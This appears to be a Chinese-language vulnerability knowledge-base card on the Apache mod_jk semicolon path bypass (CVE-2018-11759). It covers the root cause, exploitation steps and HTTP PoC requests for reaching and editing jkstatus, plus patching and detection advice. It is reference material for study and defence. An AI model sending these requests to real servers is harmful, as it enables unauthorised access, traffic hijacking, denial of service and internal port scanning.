---
id: web-generic-auth-apache-modjk-semicolon-jkstatus-access-control-bypass
title: Apache mod_jk 分号路径解析差异绕过 httpd 的 JkMount/Location 访问控制（CVE-2018-11759）：/jkstatus; 未授权进入 jkstatus，读拓扑或改 AJP worker 劫持流量
type: scenario
domain: web
path: web/generic/auth
technique: apache-modjk-semicolon-path-jkstatus-access-control-bypass
tags:
- apache
- httpd
- mod_jk
- tomcat
- ajp
- jkstatus
- auth-bypass
- access-control
- path-parsing
- semicolon
- parser-differential
- information-disclosure
- cve-2018-11759
cve:
- CVE-2018-11759
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: mod_jk 1.2.0 - 1.2.44（原文标注；1.2.46 提供补丁）
verification:
  verified_by: V1366
  verified_at: '2026-12-18T15:46:40+08:00'
  notes: 已对照原文与 5 张图片核对：受影响版本 mod_jk 1.2.0-1.2.44（原文明确写出，1.2.46 提供补丁）、CVE-2018-11759（正文一处笔误 11795，以标题与时间线为准）、CVE-2018-1323 影响 ≤1.2.42 由 1.2.43 修复、<Location /jkstatus>+Require ip 127.0.0.1 配置与 /jkstatus; 绕过、/jkstatus;?cmd=dump 的 ServerRoot=/etc/httpd、worker.list=loadbalancer,status、worker.node1.host=cve-2018-11759_client1_1、worker.jk-status.read_only=false、Edit worker settings for node1 表单（Hostname/Port/Update Worker）、只读泄露拓扑/路径与读写可 DoS/劫持流量/内网端口扫描均与原文及图 01-05 一致；/jkstatus* 缓解写法已注明作者不确定完全防御；无来源/URL/作者字段，无比赛名，domain=web 与 path 首段一致。PoC 未执行。
url: /docs/web/generic/auth/web-generic-auth-apache-modjk-semicolon-jkstatus-access-control-bypass/
draft: false
kb_aliases:
- CVE-2018-11759
- mod_jk 访问控制绕过
- jkstatus 未授权访问
- /jkstatus; 绕过
- Apache mod_jk 分号绕过
- JkMount 绕过
- jkstatus dump
- mod_jk 1.2.0-1.2.44
---

## 一句话结论

Apache httpd 的 `<Location /jkstatus>` 前缀匹配按路径段边界生效，而 mod_jk（1.2.0–1.2.44）按 Tomcat 的“分号即路径参数分隔符”语义把 `;...` 从路径里剥掉：于是请求 `/jkstatus;` 既不命中 `<Location /jkstatus>` 里的 `Require ip 127.0.0.1` 等访问控制，又仍被 mod_jk 路由到 jk-status 处理器，未授权即进入 JK Status Manager——只读时可 `;?cmd=dump` 读出内部 worker 主机/IP/端口/路由与 httpd 绝对路径，读写时可 `;?cmd=edit...` 改 AJP worker 的 Hostname/Port 实现流量劫持、拒绝服务或内网端口扫描（CVE-2018-11759；同样手法可绕过 JkMount 定义的任意端点访问控制）。

## 原理

- **路径解析差异（parser differential）**：Apache httpd 把 URL 路径里的分号 `;` 当普通字符，Tomcat 则把它当路径参数/查询分隔符（类似 `?`），`;` 之后到下一个 `/` 之前的内容会被当作 path parameter 剥掉。此前 CVE-2018-1323（mod_jk ≤ 1.2.42，1.2.43 修复）就利用这一点做路径穿越：`http://server/java_app/..;` 对 httpd 只是普通路径被原样转发，到 Tomcat 侧 `..;` 被解析成 `..`。1.2.43 的补丁只堵了特定穿越（补丁第三遍 pass 才处理 `/xxx/..;foo=bar` 这类带路径参数的段），没有解决 mod_jk 对分号路径解析方式的核心问题。
- **为什么 `/jkstatus;` 绕过 `<Location /jkstatus>`**：httpd 的 `<Location>` 前缀匹配要求 `/jkstatus` 之后是 `/` 或路径结束，`/jkstatus;` 的下一个字符是 `;`，落在该 Location 块之外，块内的 `Require ip 127.0.0.1` 不生效；而 mod_jk 仍会剥掉分号路径参数，把 `/jkstatus;...` 归一到 `/jkstatus` 交给 jk-status 处理器。检查（httpd Location）与执行（mod_jk/Tomcat 路由）看到的路径不一致，就形成访问控制绕过。
- **分号后的查询串照样解析**：`/jkstatus;?cmd=dump`、`/jkstatus;?cmd=edit&...` 中的 GET 参数能正常提交给 jkstatus 页面，所以绕过之后可以直接操作 JK Status Manager。
- **jkstatus 的权限与影响**：jkstatus 是 mod_jk 的管理界面，`worker.jk-status.read_only=false` 时为读写。只读权限会公开内部服务器主机名、IP、端口、mod_jk 服务的 worker/路由，以及 httpd 在文件系统上的绝对路径（dump 里可见 `ServerRoot=/etc/httpd`、`worker.node*.host/port/type=ajp13` 等）；读写权限可修改 AJP 连接配置：把 worker 端口改错会让所有由 mod_jk 供服务的应用不可用（拒绝服务）；把 AJP 目标指向攻击者控制的服务器可劫持所有经 mod_jk 的 Web 流量；把 AJP 目标改为内网主机:端口后，根据返回错误信息差异（Bad Gateway 与 Service Unavailable，取决于提交的 AJP 端口是否有效）可做内网 TCP 端口扫描。
- **为什么是漏洞**：访问控制本应挡住外部的 jkstatus/受 JkMount 保护的端点，但 httpd 与 mod_jk 对同一 URI 的分号语义不同导致路径归一化绕过；作者原文指出“通过 JkMount 指令定义任何端点的访问控制都有可能被分号注入绕过”。

## 触发条件

- Apache httpd 加载 mod_jk Connector，版本在 1.2.0–1.2.44（1.2.46 修复）。
- 用 httpd 的 `<Location /jkstatus>`（或其它按路径段前缀/Location 定义的规则）+ `Require ip` 等方式限制 jkstatus 的访问，位于同一 httpd 上。
- 启用了 jkstatus 管理界面（`JkMount jk-status` 等）；若为读写权限（`worker.jk-status.read_only=false`）可直接改 AJP worker 配置。
- 攻击者能访问 httpd 对外端口；`/jkstatus` 直连返回 403 等拒绝响应以确认存在限制。

## 利用步骤

1. 访问 `http://target/jkstatus`，得到 `Forbidden`（`Require ip` 拒绝），确认目标存在 jkstatus 访问控制。
2. 在路径后注入分号：`GET /jkstatus;`，返回 200 的 `JK Status Manager for <host>:80` 页面（Apache/2.x mod_jk/1.2.44，可见 worker 列表与端口）。
3. 只读信息收集：`GET /jkstatus;?cmd=dump`，读取 Configuration Data：`ServerRoot=/etc/httpd`、`worker.list=...`、各 `worker.nodeN.host/port/type=ajp13`、`worker.jk-status.read_only=false` 等。
4. 读写时改 AJP worker：`GET /jkstatus;?cmd=edit&from=show&w=loadbalancer&sw=node1` 打开 Edit worker settings for node1 表单，修改 Hostname/Port 后点 Update Worker：
   - 把 Port 改错或停止 worker → 所有经 mod_jk 的应用拒绝服务/截断；
   - 把 Hostname/Port 指向攻击者自建的 AJP 服务 → 劫持所有经 mod_jk 的流量；
   - 把目标改为内网 `host:port`，按返回的 Bad Gateway / Service Unavailable 差异探测端口是否有效 → 内网 TCP 端口扫描。
5. 同样在任意受 JkMount 保护的端点路径后加分号（`/protected;`）尝试绕过其访问控制。

## PoC

httpd 侧被绕过的典型配置（原文）：

```apache
<Location /jkstatus>
    JkMount jk-status
    Require ip 127.0.0.1
</Location>
```

```http
GET /jkstatus HTTP/1.1
Host: target
# 403 Forbidden（You don't have permission to access /jkstatus on this server.）

GET /jkstatus; HTTP/1.1
Host: target
# 200 JK Status Manager for target:80（绕过成功，显示 worker 状态与 host/port）

GET /jkstatus;?cmd=dump HTTP/1.1
Host: target
# 200 Configuration Data：
# ServerRoot=/etc/httpd
# worker.list=loadbalancer,status
# worker.node1.port=8009
# worker.node1.host=cve-2018-11759_client1_1
# worker.node1.type=ajp13
# worker.jk-status.read_only=false

GET /jkstatus;?cmd=edit&from=show&w=loadbalancer&sw=node1 HTTP/1.1
Host: target
# 200 Edit worker settings for node1（Hostname/Port/超时参数表单，Update Worker 提交）
```

## 变体与关联

- 前置漏洞 CVE-2018-1323（mod_jk ≤ 1.2.42，1.2.43 修复）：`http://server/java_app/..;` 利用 httpd 与 Tomcat 对 `..;` 的解析差异做路径穿越；本卡是同一分号语义根因未被修完后的访问控制绕过（CVE-2018-11759）。
- 变体：任何由 JkMount 指令定义访问控制的端点（不只 jkstatus）都可尝试在路径中注入 `;` 及 `;?` 参数绕过。
- 同类分号路径解析差异鉴权绕过（其他组件）：[[web-java-component-tomcat-coyoteadapter-semicolon-normalize-parser-differential]]、[[web-generic-auth-nginx-proxy-pass-no-slash-weblogic-semicolon-path-param-bypass]]、[[web-generic-auth-undertow-semicolon-path-filter-controller-bypass]]、[[web-generic-auth-f5-bigip-cve-2020-5902-tmui-semicolon-path-bypass-tmsh-rce]]。
- AJP 协议本身的其他攻击面见 [[web-java-component-tomcat-cve-2020-1938-ajp-include-attribute-jsp-rce]]。
- 边界：mod_jk 升级到 1.2.46+ 修复；jkstatus 被更外层（如反代）完全拒绝、或未启用 jkstatus 时无效。

## 检测与防御

- 升级 mod_jk 到 1.2.46 及以上（1.2.46 已提供对应补丁）。
- 缓解：把 Location 值写成带通配的 `/jkstatus*` 形式（原文提到的缓解措施，作者注明不一定能完全防御）；更稳妥的是在网络边界禁止外部访问 jkstatus，把 jkstatus 的 `read_only` 设为 true 或关闭 JkMount jk-status。
- 审计：检查 httpd 中所有依赖 `<Location>`/`Require ip` 保护的 JkMount 端点，避免把安全检查建立在按段匹配的原始 URI 上。
- 检测：访问日志中出现 `/jkstatus;`、`/jkstatus;?cmd=`、带分号的 JkMount 端点请求；非管理 IP 访问 jkstatus 或出现 `cmd=dump`/`cmd=edit` 参数；worker 配置被修改或流量突然被引向陌生 AJP 地址。
